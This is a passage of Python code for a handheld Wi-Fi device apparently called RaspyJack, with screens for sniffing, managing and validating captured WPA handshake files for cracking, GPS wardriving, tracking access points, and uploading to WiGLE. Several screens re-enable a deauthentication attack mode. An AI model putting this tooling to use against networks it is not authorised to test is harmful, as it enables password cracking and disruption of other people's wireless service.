                    elif b2=="OK": send_raw(f"SNIFF {OPTIONS[oi]}"); draw([f"+ Sniff: {OPTIONS[oi]}"], title="SNIFF"); time.sleep(1); break
                    else: break
            elif idx==2: send_raw("START"); draw(["+ Scan started"], title="SCAN"); time.sleep(1)
            elif idx==3: send_raw("STOP"); draw(["+ Scan stopped"], title="SCAN"); time.sleep(1)
            elif idx==4: send_raw("TARGET CLEAR"); draw(["+ Target cleared"], title="SETTINGS"); time.sleep(1)
            elif idx==5:
                draw(["! Factory reset?","~ ALL C5 settings","---","OK=yes  KEY1=no"], title="FACTORY")
                b2=wait_btn("OK","KEY1","KEY2","KEY3")
                if b2=="OK": send_raw("FACTORY"); draw(["+ C5 reset!","~ defaults restored"], title="FACTORY"); time.sleep(2)
            elif idx==6:
                PORTS=detect_ports(); pi=PORTS.index(cfg["port"]) if cfg["port"] in PORTS else 0
                while True:
                    draw([f"> {PORTS[pi].replace('/dev/','')}",f"~ {pi+1}/{len(PORTS)} ports","~ L/R=change","OK=save  KEY1=back"], title="C5 PORT")
                    b2=wait_btn("LEFT","RIGHT","OK","KEY1","KEY3")
                    if b2=="LEFT": pi=(pi-1)%len(PORTS)
                    elif b2=="RIGHT": pi=(pi+1)%len(PORTS)
                    elif b2=="OK": cfg["port"]=PORTS[pi]; save_config(cfg); draw([f"+ Saved!",f"~ {PORTS[pi]}","~ restart to apply"], title="C5 PORT"); time.sleep(2); break
                    else: break
            elif idx==7:
                PORTS=detect_ports(); pi=PORTS.index(wroom_cfg["port"]) if wroom_cfg["port"] in PORTS else 0
                while True:
                    w_sym = ("+ " if _wconnected else "~ ")
                    draw([f"> {PORTS[pi].replace('/dev/','')}",f"~ {pi+1}/{len(PORTS)} ports",f"{w_sym}WROOM {'ok' if _wconnected else 'offline'}","~ L/R=change","OK=save  KEY1=back"], title="WROOM PORT")
                    b2=wait_btn("LEFT","RIGHT","OK","KEY1","KEY3")
                    if b2=="LEFT": pi=(pi-1)%len(PORTS)
                    elif b2=="RIGHT": pi=(pi+1)%len(PORTS)
                    elif b2=="OK": wroom_cfg["port"]=PORTS[pi]; save_wroom_config(wroom_cfg); draw([f"+ Saved!",f"~ {PORTS[pi]}","~ restart to apply"], title="WROOM PORT"); time.sleep(2); break
                    else: break

def screen_captures():
    def load_captures():
        files = (
            glob.glob(os.path.join(CAPTURE_SAVE_DIR_C5,   "*.hc22000")) +
            glob.glob(os.path.join(CAPTURE_SAVE_DIR_WROOM,"*.hc22000")) +
            glob.glob(os.path.join(CAPTURE_SAVE_DIR,      "*.hc22000"))
        )
        return sorted(set(files), reverse=True)
    def verify_file(path):
        try:
            with open(path) as f: lines=[l.strip() for l in f if l.strip() and not l.startswith("#")]
            if not lines: return False,"empty file"
            if path.endswith(".hc22000"):
                for line in lines:
                    parts=line.split("*")
                    if len(parts)<9 or parts[0]!="WPA": return False,"bad format"
                    mic=parts[2]
                    if len(mic)!=32 or mic=="0"*32: return False,"bad MIC"
                return True,"hc22000 ok"
            raw=[l for l in lines if l.startswith("DUMP|")]
            has_beacon=any("|BEACON|" in l for l in raw)
            eapol_nums=sorted(set(int(l.split("|")[2]) for l in raw if "|EAPOL|" in l and len(l.split("|"))>=3 and l.split("|")[2].isdigit()))
            ssid=""
            with open(path) as f:
                for l in f:
                    if l.startswith("# SSID:"): ssid=l[7:].strip()[:12]; break
            if not has_beacon: return False,"no beacon"
            if not eapol_nums: return False,"no EAPOL"
            mic_ok,mic_r=verify_dump_mic(raw)
            if not mic_ok: return False,f"MIC:{mic_r[:10]}"
            return True,f"{ssid or 'unknown'} E:{eapol_nums}"
        except Exception as e: return False,str(e)[:14]

    while True:
        files=load_captures()
        if not files:
            draw(["~ No captures yet","~ /captures/c5/","~ /captures/wroom/","---","~ KEY1=back"], title="CAPTURES")
            wait_btn("KEY1","KEY2","KEY3"); return
        idx=0; offset=0; vis=7
        while True:
            lines=[]
            for i in range(vis):
                fi=offset+i
                if fi>=len(files): lines.append(""); continue
                fname=os.path.basename(files[fi])[:15]; ok,_=verify_file(files[fi])
                mark="+ " if ok else "! "; prefix="> " if fi==idx else mark
                lines.append(f"{prefix}{fname}")
            lines.append("---"); lines.append("~ 1=del 2=delALL 3=back")
            draw(lines, title=f"CAPS {idx+1}/{len(files)}")
            btn=wait_btn("UP","DOWN","OK","KEY1","KEY2","KEY3")
            if btn=="UP":
                if idx>0: idx-=1
                if idx<offset: offset=idx
            elif btn=="DOWN":
                if idx<len(files)-1: idx+=1
                if idx>=offset+vis: offset=idx-vis+1
            elif btn=="KEY3": return
            elif btn=="KEY1":
                sel_path=files[idx]; sel_fname=os.path.basename(sel_path)
                draw(["! DELETE THIS?",f"~ {sel_fname[:17]}","---","OK=yes  KEY3=no"], title="CONFIRM")
                b=wait_btn("OK","KEY3")
                if b=="OK":
                    try:
                        os.remove(sel_path)
                        paired=os.path.join(DUMP_SAVE_DIR, os.path.basename(sel_path).replace(".hc22000",".dump")) if sel_path.endswith(".hc22000") else os.path.join(CAPTURE_SAVE_DIR, os.path.basename(sel_path).replace(".dump",".hc22000"))
                        if os.path.exists(paired): os.remove(paired)
                        draw(["+ Deleted!"], title="CAPTURES"); time.sleep(0.8)
                        files=load_captures()
                        if not files: return
                        if idx>=len(files): idx=max(0,len(files)-1)
                        offset=max(0,idx-vis+1)
                    except Exception as e: draw([f"! {str(e)[:16]}"], title="ERROR"); time.sleep(1)
            elif btn=="KEY2":
                draw(["! DELETE ALL?",f"~ {len(files)} files","---","OK=yes  KEY3=no"], title="CONFIRM")
                b=wait_btn("OK","KEY3")
                if b=="OK":
                    count=0
                    for fpath in files:
                        try: os.remove(fpath); count+=1
                        except Exception: pass
                        paired=fpath.replace(".hc22000",".dump")
                        try:
                            if os.path.exists(paired): os.remove(paired)
                        except Exception: pass
                    draw([f"+ Deleted {count}!","~ all captures gone"], title="CAPTURES"); time.sleep(1); return
            elif btn=="OK":
                path=files[idx]; fname=os.path.basename(path); ok,detail=verify_file(path); size_kb=os.path.getsize(path)//1024
                FILE_ACTIONS=["View Info","Delete"]; ai=0
                while True:
                    alines=[f"{'+ ' if ok else '! '}{detail[:14]}",f"~ {fname[:17]}","---"]
                    for i,a in enumerate(FILE_ACTIONS): alines.append(f"{('> ' if i==ai else '  ')}{a}")
                    draw(alines[:10], title="FILE")
                    ab=wait_btn("UP","DOWN","OK","KEY1","KEY3")
                    if ab=="UP": ai=(ai-1)%len(FILE_ACTIONS)
                    elif ab=="DOWN": ai=(ai+1)%len(FILE_ACTIONS)
                    elif ab in ("KEY1","KEY3"): break
                    elif ab=="OK":
                        if FILE_ACTIONS[ai]=="View Info":
                            draw([f"{'+ OK' if ok else '! BAD'}: {detail[:12]}",f"~ {fname[:17]}",f"~ size: {size_kb}KB",f"~ {path[-20:]}","---","~ KEY1=back"], title="INFO")
                            wait_btn("KEY1","KEY2","KEY3")
                        elif FILE_ACTIONS[ai]=="Delete":
                            draw(["! DELETE?",f"~ {fname[:17]}","---","OK=yes  KEY1=no"], title="CONFIRM")
                            b3=wait_btn("OK","KEY1","KEY3")
                            if b3=="OK":
                                try:
                                    os.remove(path)
                                    paired=path.replace(".hc22000",".dump")
                                    if os.path.exists(paired): os.remove(paired)
                                    draw(["+ Deleted!"], title="CAPTURES"); time.sleep(0.8); break
                                except Exception as e: draw([f"! {str(e)[:16]}"], title="ERROR"); time.sleep(1)
                files=load_captures()
                if not files: return
                if idx>=len(files): idx=max(0,len(files)-1)
                offset=max(0,idx-vis+1)

# ── Wigle upload ──────────────────────────────────────────────────────────────
def screen_wigle_upload():
    try:
        import requests as _requests
    except ImportError:
        draw(["! requests missing", "~ pip install requests", "~ KEY3=back"], title="WIGLE")
        wait_btn("KEY1","KEY2","KEY3"); return

    cfg = load_wigle_config()
    api_name  = cfg.get("api_name", "")
    api_token = cfg.get("api_token", "")
    if not api_name or not api_token:
        draw(["! No credentials", "~ Create wigle_config", "~ .json next to script", "~ KEY3=back"], title="WIGLE")
        wait_btn("KEY1","KEY2","KEY3"); return

    try:
        files = sorted(glob.glob(os.path.join(WARDRIVE_DIR, "wardrive_*.csv")), reverse=True)
    except Exception:
        files = []
    if not files:
        draw(["~ No wardrive files", "~ Go wardrive first!", "~ KEY3=back"], title="WIGLE")
        wait_btn("KEY1","KEY2","KEY3"); return

    upload_log = load_wigle_log()
    idx = 0; vis = 5

    while True:
        offset = max(0, idx - vis + 1)
        lines  = []
        for i, fp in enumerate(files[offset:offset+vis]):
            fname    = os.path.basename(fp)
            uploaded = fname in upload_log
            mark     = "+ " if uploaded else "  "
            prefix   = "> " if (i + offset) == idx else mark
            date_str = upload_log[fname]["date"][:10] if uploaded else "not yet"
            lines.append(f"{prefix}{fname[-14:]} {date_str[-5:]}")
        lines += ["---", "OK=upload K2=del K3=back"]
        draw(lines, title="WIGLE")
        btn = wait_btn("UP","DOWN","OK","KEY1","KEY2","KEY3")

        if btn == "UP":     idx = max(0, idx - 1)
        elif btn == "DOWN": idx = min(len(files)-1, idx + 1)
        elif btn in ("KEY1","KEY3"): return

        elif btn == "KEY2":
            # Delete selected wardrive CSV file
            fp    = files[idx]
            fname = os.path.basename(fp)
            draw(["! DELETE FILE?",
                  f"~ {fname[-20:]}",
                  "---",
                  "OK=yes  KEY3=no"], title="WIGLE DEL")
            b = wait_btn("OK","KEY3")
            if b == "OK":
                try:
                    os.remove(fp)
                    # also remove from upload log if present
                    if fname in upload_log:
                        del upload_log[fname]
                        save_wigle_log(upload_log)
                    draw(["+ File deleted!"], title="WIGLE DEL")
                    time.sleep(0.8)
                    # refresh file list
                    try:
                        files = sorted(glob.glob(os.path.join(WARDRIVE_DIR, "wardrive_*.csv")), reverse=True)
                    except Exception:
                        files = []
                    if not files:
                        draw(["~ No wardrive files", "~ KEY3=back"], title="WIGLE")
                        wait_btn("KEY1","KEY2","KEY3"); return
                    if idx >= len(files): idx = max(0, len(files) - 1)
                except Exception as e:
                    draw([f"! {str(e)[:16]}", "~ KEY3=back"], title="WIGLE DEL")
                    wait_btn("KEY1","KEY2","KEY3")

        elif btn == "OK":
            fp    = files[idx]
            fname = os.path.basename(fp)

            if fname in upload_log:
                prev = upload_log[fname]
                draw(["! Already uploaded",
                      f"~ on {prev['date'][:16]}",
                      f"~ {prev.get('ap_count','?')} APs",
                      "---",
                      "OK=upload again",
                      "KEY3=skip"], title="WIGLE")
                b = wait_btn("OK","KEY1","KEY2","KEY3")
                if b != "OK": continue

            draw(["Upload?", f"~ {fname[-20:]}", "---", "OK=yes  KEY3=no"], title="WIGLE")
            b = wait_btn("OK","KEY1","KEY2","KEY3")
            if b != "OK": continue

            draw(["~ Uploading...", f"~ {fname[-20:]}"], title="WIGLE")
            try:
                with open(fp, "rb") as fh:
                    resp = _requests.post(
                        WIGLE_API_URL,
                        auth=(api_name, api_token),
                        files={"file": (fname, fh, "text/csv")},
                        data={"donate": "false"},
                        timeout=30,
                    )
                if resp.status_code == 200:
                    rj = resp.json()
                    if rj.get("success"):
                        results  = rj.get("results", {})
                        size_kb  = results.get("filesize", 0) // 1024
                        transids = results.get("transids", [])
                        trans_id = transids[0].get("transId", "?") if transids else "?"
                        observer = rj.get("observer", "?")

                        ap_count = 0
                        try:
                            with open(fp) as f:
                                for line in f:
                                    s = line.strip()
                                    if s and not s.startswith("WigleWifi") and not s.startswith("MAC"):
                                        ap_count += 1
                        except Exception: pass

                        upload_log[fname] = {
                            "date":     time.strftime("%Y-%m-%d %H:%M:%S"),
                            "trans_id": trans_id,
                            "size_kb":  size_kb,
                            "ap_count": ap_count,
                            "observer": observer,
                        }
                        save_wigle_log(upload_log)
                        open(fp + ".uploaded", "w").close()

                        anon_warn = "! anon-check API key" if observer == "anonymous" else f"~ user: {observer[:12]}"
                        draw([f"+ Upload OK!",
                              f"~ {ap_count} APs  {size_kb}KB",
                              f"~ id: {trans_id}",
                              anon_warn,
                              "~ KEY3=back"], title="WIGLE")
                    else:
                        msg = str(rj.get("message","?"))[:16]
                        draw(["! Wigle rejected", f"~ {msg}", "~ KEY3=back"], title="WIGLE")
                else:
                    draw([f"! HTTP {resp.status_code}", "~ KEY3=back"], title="WIGLE")
            except Exception as e:
                draw(["! Error:", f"~ {str(e)[:16]}", "~ KEY3=back"], title="WIGLE")
            wait_btn("KEY1","KEY2","KEY3")


# ── Wardriving — C5 single ────────────────────────────────────────────────────
def screen_wardriving():
    global _gps_fix, _gps_lat, _gps_lon

    if not _wait_for_gps_lock():
        return

    os.makedirs(WARDRIVE_DIR, exist_ok=True)
    # NEW: per-session filename — timestamp to the second so every run is a fresh file
    session_ts = time.strftime("%Y%m%d_%H%M%S")
    csv_path   = os.path.join(WARDRIVE_DIR, f"wardrive_{session_ts}.csv")

    wigle_header = (
        "WigleWifi-1.4,appRelease=RaspyJack,model=ESP32-C5,"
        "release=1.0.0,device=RaspyJack,display=LCD1in44,"
        "board=ESP32-C5,brand=Espressif\n"
        "MAC,SSID,AuthMode,FirstSeen,Channel,RSSI,"
        "CurrentLatitude,CurrentLongitude,AltitudeMeters,AccuracyMeters,Type\n"
    )
    try:
        with open(csv_path, "w") as f:
            f.write(wigle_header)
    except Exception as e:
        draw([f"! csv err: {str(e)[:14]}"], title="WARDRIVE"); time.sleep(1.5); return

    ap_table    = {}
    seen_bssids = set()
    ap_count    = 0

    send_raw("STOP");          time.sleep(0.1)
    send_raw("WARD OFF");      time.sleep(0.1)
    send_raw("HISTORY CLEAR"); time.sleep(0.1)
    send_raw("CHAN RESET");    time.sleep(0.1)
    send_raw("WARD ON");       time.sleep(0.1)
    send_raw("START")

    now_str  = lambda: time.strftime("%Y-%m-%d %H:%M:%S")
    spinner  = ["\\", "|", "/", "-"]
    si       = 0
    list_idx = 0

    def _drain_queue():
        nonlocal ap_count
        try:
            while True:
                line = _rx_queue.get_nowait()
                if not line.startswith("WARD|"): continue
                parts = {}
                for tok in line[5:].split("|"):
                    if "=" in tok:
                        k, v = tok.split("=", 1)
                        parts[k.strip()] = v.strip()
                bssid = parts.get("bssid", "").upper()
                if not bssid: continue

                rssi_raw = parts.get("rssi", "0")
                try:    rssi_int = int(rssi_raw)
                except: rssi_int = -999

                ssid = parts.get("ssid", "")
                enc  = parts.get("enc",  "")
                ch   = parts.get("ap_ch", parts.get("scan_ch", "0"))
                try:    lat = float(parts.get("lat", str(_gps_lat)))
                except: lat = _gps_lat
                try:    lon = float(parts.get("lon", str(_gps_lon)))
                except: lon = _gps_lon
                fix = parts.get("fix", "0") == "1" or _gps_fix

                if bssid not in ap_table:
                    ap_table[bssid] = {
                        "ssid": ssid, "enc": enc, "ch": ch,
                        "rssi": rssi_int, "lat": lat, "lon": lon, "fix": fix,
                    }
                else:
                    ap_table[bssid]["rssi"] = rssi_int

                is_new = parts.get("new", "0") == "1"
                if is_new and bssid not in seen_bssids:
                    seen_bssids.add(bssid)
                    auth_tag = f"[{enc}]" if enc else "[?]"
                    acc      = "10" if fix else "9999"
                    csv_line = (
                        f"{bssid},{ssid},{auth_tag},{now_str()},{ch},{rssi_raw},"
                        f"{lat:.6f},{lon:.6f},0,{acc},WIFI\n"
                    )
                    try:
                        with open(csv_path, "a") as f:
                            f.write(csv_line)
                        ap_count += 1
                    except Exception as e:
                        draw([f"! write err: {str(e)[:14]}"], title="WARDRIVE")
                        time.sleep(0.5)
        except queue.Empty:
            pass

    def _render_list(idx):
        gps_lbl = "+ GPS" if _gps_fix else "~ GPS"
        sorted_aps = sorted(ap_table.items(), key=lambda x: x[1]["rssi"], reverse=True)
        vis = 4
        offset = max(0, idx - vis + 1)
        lines = [f"@ {ap_count} APs  {gps_lbl}"]
        for i, (bssid, info) in enumerate(sorted_aps[offset:offset+vis]):
            ssid_str = (info["ssid"] or bssid)[:11]
            rssi_str = str(info["rssi"])
            prefix   = "> " if (i + offset) == idx else "  "
            lines.append(f"{prefix}{ssid_str:<11} {rssi_str:>4}")
        lines += ["---", f"~ scan {spinner[si%4]} OK=track K3=stop"]
        draw(lines, title="WARDRIVE")

    def _tracker_mode(bssid, ssid):
        peak_rssi  = -999
        peak_time  = 0
        prev_rssi  = -999
        tsi        = 0
        BAR_FULL = 14

        def _rssi_bar(rssi):
            pct = max(0.0, min(1.0, (rssi + 90) / 60.0))
            filled = int(pct * BAR_FULL)
            return "█" * filled + "░" * (BAR_FULL - filled)

        def _trend(cur, prev):
            if prev == -999 or cur == prev: return "  ~ steady"
            return "  ▲ closer" if cur > prev else "  ▼ farther"

        while True:
            btn = get_btn_nowait()
            if btn in ("KEY1", "KEY3"): return
            if btn == "KEY2":
                send_raw("WARD OFF"); send_raw("DEAUTH ON")
                send_raw("SNIFF ON"); send_raw("STOP")
                return

            _drain_queue()

            cur_rssi = ap_table.get(bssid, {}).get("rssi", -999)
            if cur_rssi != -999 and cur_rssi > peak_rssi:
                peak_rssi = cur_rssi
                peak_time = time.time()

            trend_str  = _trend(cur_rssi, prev_rssi)
            bar_str    = _rssi_bar(cur_rssi) if cur_rssi != -999 else "░" * BAR_FULL
            rssi_disp  = f"{cur_rssi} dBm" if cur_rssi != -999 else "no signal"
            peak_ago   = int(time.time() - peak_time) if peak_time else 0
            peak_str   = f"peak:{peak_rssi}dBm {peak_ago}s ago" if peak_time else "peak: --"
            ssid_disp  = (ssid or bssid)[:18]

            draw([
                f"@ {ssid_disp}",
                f"~ {bssid}",
                "---",
                f"  {bar_str}",
                f"@ {rssi_disp}",
                f"{trend_str}",
                f"~ {peak_str[:18]}",
                "---",
                "~ K1=list K3=stop",
            ], title="TRACKER")

            prev_rssi = cur_rssi
            tsi += 1
            time.sleep(0.15)

    while True:
        btn = get_btn_nowait()

        if btn == "KEY3":
            send_raw("WARD OFF")
            break
        if btn == "KEY2":
            send_raw("WARD OFF"); send_raw("DEAUTH ON")
            send_raw("SNIFF ON"); send_raw("STOP")
            return
        if btn == "KEY1":
            send_raw("WARD OFF"); time.sleep(0.1)
            screen_wigle_upload()
            send_raw("WARD ON"); time.sleep(0.1); send_raw("START")

        if btn == "OK":
            sorted_aps = sorted(ap_table.items(), key=lambda x: x[1]["rssi"], reverse=True)
            if sorted_aps:
                bssid, info = sorted_aps[list_idx] if list_idx < len(sorted_aps) else sorted_aps[0]
                _tracker_mode(bssid, info.get("ssid", ""))

        if btn == "UP":
            sorted_aps = sorted(ap_table.items(), key=lambda x: x[1]["rssi"], reverse=True)
            list_idx = max(0, list_idx - 1)
        if btn == "DOWN":
            sorted_aps = sorted(ap_table.items(), key=lambda x: x[1]["rssi"], reverse=True)
            list_idx = min(max(0, len(sorted_aps) - 1), list_idx + 1)

        _drain_queue()
        si += 1
        _render_list(list_idx)
        time.sleep(0.12)

    send_raw("WARD OFF");  time.sleep(0.1)
    send_raw("DEAUTH ON"); time.sleep(0.1)
    send_raw("SNIFF ON");  time.sleep(0.1)
    draw([
        f"+ Done! {ap_count} APs",
        f"~ {csv_path[-22:]}",
        "---",
        "~ KEY3=back",
    ], title="WARDRIVE")
    wait_btn("KEY1", "KEY2", "KEY3")


# ── Dual Wardriving — C5 (5GHz) + WROOM (2.4GHz) ─────────────────────────────
def screen_wardriving_dual():
    global _gps_fix, _gps_lat, _gps_lon

    if not _wait_for_gps_lock():
        return

    os.makedirs(WARDRIVE_DIR, exist_ok=True)
    # NEW: per-session filename
    session_ts = time.strftime("%Y%m%d_%H%M%S")
    csv_path   = os.path.join(WARDRIVE_DIR, f"wardrive_dual_{session_ts}.csv")

    wigle_header = (
        "WigleWifi-1.4,appRelease=RaspyJack,model=C5+WROOM,"
        "release=1.0.0,device=RaspyJack,display=LCD1in44,"
        "board=ESP32-C5+WROOM,brand=Espressif\n"
        "MAC,SSID,AuthMode,FirstSeen,Channel,RSSI,"
        "CurrentLatitude,CurrentLongitude,AltitudeMeters,AccuracyMeters,Type\n"
    )
    try:
        with open(csv_path, "w") as f:
            f.write(wigle_header)
    except Exception as e:
        draw([f"! csv err: {str(e)[:14]}"], title="DUAL WARD")
        time.sleep(1.5)
        return

    ap_table    = {}
    seen_bssids = set()
    count_total = 0
    count_5g    = 0
    count_2g    = 0

    send_raw("STOP");          time.sleep(0.1)
    send_raw("WARD OFF");      time.sleep(0.1)
    send_raw("HISTORY CLEAR"); time.sleep(0.1)
    send_raw("BAND 5G");       time.sleep(0.2)
    send_raw("CHAN RESET");    time.sleep(0.1)
    send_raw("WARD ON");       time.sleep(0.1)
    send_raw("START")

    wroom_send("STOP");          time.sleep(0.1)
    wroom_send("WARD OFF");      time.sleep(0.1)
    wroom_send("HISTORY CLEAR"); time.sleep(0.1)
    wroom_send("BAND 2G");       time.sleep(0.2)
    wroom_send("CHAN RESET");    time.sleep(0.1)
    wroom_send("WARD ON");       time.sleep(0.1)
    wroom_send("START")

    now_str  = lambda: time.strftime("%Y-%m-%d %H:%M:%S")
    spinner  = ["\\", "|", "/", "-"]
    si       = 0
    list_idx = 0

    def _write_csv(bssid, info):
        enc      = info.get("enc", "")
        auth_tag = f"[{enc}]" if enc else "[?]"
        acc      = "10" if info.get("fix") else "9999"
        lat      = info.get("lat", 0.0)
        lon      = info.get("lon", 0.0)
        ch       = info.get("ch", "0")
        rssi     = info.get("rssi", 0)
        ssid     = info.get("ssid", "")
        csv_line = (
            f"{bssid},{ssid},{auth_tag},{now_str()},{ch},{rssi},"
            f"{lat:.6f},{lon:.6f},0,{acc},WIFI\n"
        )
        try:
            with open(csv_path, "a") as f:
                f.write(csv_line)
        except Exception as e:
            draw([f"! write err: {str(e)[:14]}"], title="DUAL WARD")
            time.sleep(0.3)

    def _drain(src_queue, band_label):
        nonlocal count_total, count_5g, count_2g
        try:
            while True:
                line = src_queue.get_nowait()
                if not line.startswith("WARD|"):
                    continue
                if "WARD|tick" in line:
                    continue

                parts = {}
                for tok in line[5:].split("|"):
                    if "=" in tok:
                        k, v = tok.split("=", 1)
                        parts[k.strip()] = v.strip()

                bssid = parts.get("bssid", "").upper()
                if not bssid:
                    continue

                rssi_raw = parts.get("rssi", "0")
                try:    rssi_int = int(rssi_raw)
                except: rssi_int = -999

                ssid = parts.get("ssid", "")
                enc  = parts.get("enc",  "")
                ch   = parts.get("ap_ch", parts.get("scan_ch", "0"))
                try:    lat = float(parts.get("lat", str(_gps_lat)))
                except: lat = _gps_lat
                try:    lon = float(parts.get("lon", str(_gps_lon)))
                except: lon = _gps_lon
                fix = _gps_fix

                is_new = bssid not in seen_bssids

                if bssid not in ap_table:
                    ap_table[bssid] = {
                        "ssid": ssid, "enc": enc, "ch": ch,
                        "rssi": rssi_int, "lat": lat, "lon": lon,
                        "fix": fix, "band": band_label,
                    }
                else:
                    ap_table[bssid]["rssi"] = rssi_int
                    if fix and not ap_table[bssid].get("fix"):
                        ap_table[bssid]["lat"] = lat
                        ap_table[bssid]["lon"] = lon
                        ap_table[bssid]["fix"] = fix

                if is_new:
                    seen_bssids.add(bssid)
                    count_total += 1
                    if band_label == "5G":
                        count_5g += 1
                    else:
                        count_2g += 1
                    ap_table[bssid]["rssi"] = rssi_int
                    _write_csv(bssid, ap_table[bssid])

        except queue.Empty:
            pass

    def _render(list_idx):
        gps_lbl = "+ GPS" if _gps_fix else "~ GPS"
        sorted_aps = sorted(ap_table.items(), key=lambda x: x[1]["rssi"], reverse=True)
        vis    = 3
        offset = max(0, list_idx - vis + 1)
        lines  = [
            f"@ {count_total} APs  5G:{count_5g} 2G:{count_2g}",
            f"~ {gps_lbl}  {spinner[si % 4]}",
            "---",
        ]
        for i, (bssid, info) in enumerate(sorted_aps[offset:offset + vis]):
            ssid_str  = (info["ssid"] or bssid[:9])[:10]
            rssi_str  = str(info["rssi"])
            band_str  = info.get("band", "?")
            prefix    = "> " if (i + offset) == list_idx else "  "
            lines.append(f"{prefix}{ssid_str:<10} {rssi_str:>4} {band_str}")
        lines += ["---", "~ K1=wigle K3=stop"]
        draw(lines, title="DUAL WARD")

    def _tracker_mode(bssid, ssid, band):
        peak_rssi = -999
        peak_time = 0
        prev_rssi = -999
        BAR_FULL  = 14

        def _rssi_bar(rssi):
            pct    = max(0.0, min(1.0, (rssi + 90) / 60.0))
            filled = int(pct * BAR_FULL)
            return "█" * filled + "░" * (BAR_FULL - filled)

        def _trend(cur, prev):
            if prev == -999 or cur == prev: return "  ~ steady"
            return "  ▲ closer" if cur > prev else "  ▼ farther"

        while True:
            btn = get_btn_nowait()
            if btn in ("KEY1", "KEY3"): return

            _drain(_rx_queue,   "5G")
            _drain(_wrx_queue,  "2G")

            cur_rssi = ap_table.get(bssid, {}).get("rssi", -999)
            if cur_rssi != -999 and cur_rssi > peak_rssi:
                peak_rssi = cur_rssi
                peak_time = time.time()

            bar_str   = _rssi_bar(cur_rssi) if cur_rssi != -999 else "░" * BAR_FULL
            rssi_disp = f"{cur_rssi} dBm" if cur_rssi != -999 else "no signal"
            peak_ago  = int(time.time() - peak_time) if peak_time else 0
            peak_str  = f"peak:{peak_rssi}dBm {peak_ago}s ago" if peak_time else "peak: --"

            draw([
                f"@ {(ssid or bssid)[:16]}",
                f"~ {band} {bssid[:14]}",
                "---",
                f"  {bar_str}",
                f"@ {rssi_disp}",
                f"{_trend(cur_rssi, prev_rssi)}",
                f"~ {peak_str[:18]}",
                "---",
                "~ K1=list K3=stop",
            ], title="TRACKER")

            prev_rssi = cur_rssi
            time.sleep(0.15)

    while True:
        btn = get_btn_nowait()

        if btn == "KEY3":
            send_raw("WARD OFF")
            wroom_send("WARD OFF")
            break

        if btn == "KEY2":
            send_raw("WARD OFF");   wroom_send("WARD OFF")
            send_raw("DEAUTH ON");  wroom_send("DEAUTH ON")
            send_raw("SNIFF ON");   wroom_send("SNIFF ON")
            send_raw("STOP");       wroom_send("STOP")
            return

        if btn == "KEY1":
            send_raw("WARD OFF");   time.sleep(0.1)
            wroom_send("WARD OFF"); time.sleep(0.1)
            screen_wigle_upload()
            send_raw("WARD ON");    time.sleep(0.1); send_raw("START")
            wroom_send("WARD ON");  time.sleep(0.1); wroom_send("START")

        if btn == "OK":
            sorted_aps = sorted(ap_table.items(), key=lambda x: x[1]["rssi"], reverse=True)
            if sorted_aps:
                sel_bssid, sel_info = sorted_aps[list_idx] if list_idx < len(sorted_aps) else sorted_aps[0]
                _tracker_mode(sel_bssid, sel_info.get("ssid", ""), sel_info.get("band", "?"))

        if btn == "UP":
            list_idx = max(0, list_idx - 1)
        if btn == "DOWN":
            sorted_aps = sorted(ap_table.items(), key=lambda x: x[1]["rssi"], reverse=True)
            list_idx   = min(max(0, len(sorted_aps) - 1), list_idx + 1)

        _drain(_rx_queue,  "5G")
        _drain(_wrx_queue, "2G")
        si += 1
        _render(list_idx)
        time.sleep(0.12)

    send_raw("WARD OFF");   time.sleep(0.1)
    wroom_send("WARD OFF"); time.sleep(0.1)
    send_raw("BAND ALL");   time.sleep(0.1)
    wroom_send("BAND 2G");  time.sleep(0.1)
    send_raw("DEAUTH ON");  time.sleep(0.1)
    send_raw("SNIFF ON");   time.sleep(0.1)

    draw([
        f"+ Done! {count_total} APs",
        f"~ 5G: {count_5g}  2G: {count_2g}",
        f"~ {csv_path[-22:]}",
        "---",
        "~ KEY3=back",
    ], title="DUAL WARD")
    wait_btn("KEY1", "KEY2", "KEY3")


# ── Wardrive stats ────────────────────────────────────────────────────────────
def screen_wardrive_stats():
    draw(["~ Loading stats...", "~ please wait"], title="WD STATS")

    csv_files    = sorted(glob.glob(os.path.join(WARDRIVE_DIR, "wardrive_*.csv")))
    dual_files   = sorted(glob.glob(os.path.join(WARDRIVE_DIR, "wardrive_dual_*.csv")))
    single_files = [f for f in csv_files if f not in dual_files]
    total_local  = 0
    total_5g     = 0
    total_2g     = 0
    last_date    = "never"

    for fp in csv_files:
        try:
            fname = os.path.basename(fp)
            parts = fname.replace(".csv","").split("_")
            for p in parts:
                if p.isdigit() and len(p) == 8:
                    last_date = f"{p[0:4]}-{p[4:6]}-{p[6:8]}"
            is_dual = "dual" in fname
            with open(fp) as f:
                for line in f:
                    s = line.strip()
                    if not s or s.startswith("WigleWifi") or s.startswith("MAC"):
                        continue
                    cols = s.split(",")
                    if len(cols) < 2:
                        continue
                    total_local += 1
                    if is_dual and len(cols) >= 11:
                        try:
                            ch = int(cols[4])
                            if ch > 14: total_5g += 1
                            else:       total_2g += 1
                        except Exception: pass
        except Exception:
            pass

    upload_log  = load_wigle_log()
    uploaded_ct = len(upload_log)

    stats_lines = [
        "--- Local ---",
        f"  APs logged: {total_local}",
        f"  Sessions  : {len(csv_files)}",
        f"  Single    : {len(single_files)}",
        f"  Dual      : {len(dual_files)}",
        f"  Last run  : {last_date}",
        f"  Uploaded  : {uploaded_ct}/{len(csv_files)}",
    ]
    if total_5g or total_2g:
        stats_lines += [
            f"  5GHz APs  : {total_5g}",
            f"  2GHz APs  : {total_2g}",
        ]

    cfg = load_wigle_config()
    api_name  = cfg.get("api_name", "")
    api_token = cfg.get("api_token", "")

    wigle_lines = ["--- Wigle ---"]
    if not api_name or not api_token:
        wigle_lines.append("  ! no credentials")
    else:
        try:
            import requests as _requests
            draw(["~ Fetching Wigle", "~ account stats..."], title="WD STATS")
            resp = _requests.get(
                "https://api.wigle.net/api/v2/profile/stats",
                auth=(api_name, api_token),
                timeout=10,
            )
            if resp.status_code == 200:
                rj = resp.json()
                if rj.get("success"):
                    s = rj.get("statistics", {})
                    wigle_lines += [
                        f"  user : {rj.get('user','?')[:12]}",
                        f"  rank : {s.get('rank','?')}",
                        f"  total: {s.get('discovered_wifi','?')} APs",
                        f"  month: {s.get('discovered_wifi_gps','?')}",
                        f"  pts  : {s.get('points','?')}",
                    ]
                else:
                    wigle_lines.append(f"  ! {str(rj.get('message','?'))[:14]}")
            elif resp.status_code == 401:
                wigle_lines.append("  ! bad API key")
            else:
                wigle_lines.append(f"  ! HTTP {resp.status_code}")
